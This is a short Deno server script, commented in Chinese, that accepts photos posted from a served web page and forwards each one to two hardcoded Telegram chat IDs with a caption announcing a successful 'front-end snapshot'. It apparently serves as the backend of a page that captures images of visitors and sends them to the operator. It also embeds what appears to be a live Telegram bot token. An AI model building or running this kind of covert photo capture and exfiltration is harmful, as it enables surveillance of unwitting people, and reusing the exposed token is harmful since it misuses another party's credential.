Deno.serve(async (req) => {
  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const file = formData.get('photo');
      if (!file) return new Response('No photo received', { status: 400 });

      // ⚠️ 填入你的大号和敌号 ID
      const chatIds = ['6497705917', '7919904463']; 

      for (const chatId of chatIds) {
        const tgForm = new FormData();
        tgForm.append('chat_id', chatId);
        tgForm.append('photo', file, 'capture.jpg');
        tgForm.append('caption', '📸 照妖镜前端抓拍成功！');

        const res = await fetch('https://api.telegram.org/bot8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg/sendPhoto', {
          method: 'POST',
          body: tgForm,
        });

        if (!res.ok) {
          const errText = await res.text();
          console.error(`发给 ${chatId} 失败:`, errText);
        }
      }

      return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  // GET 请求返回前端 HTML
  const html = await Deno.readTextFile("./index.html");
  return new Response(html, { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
});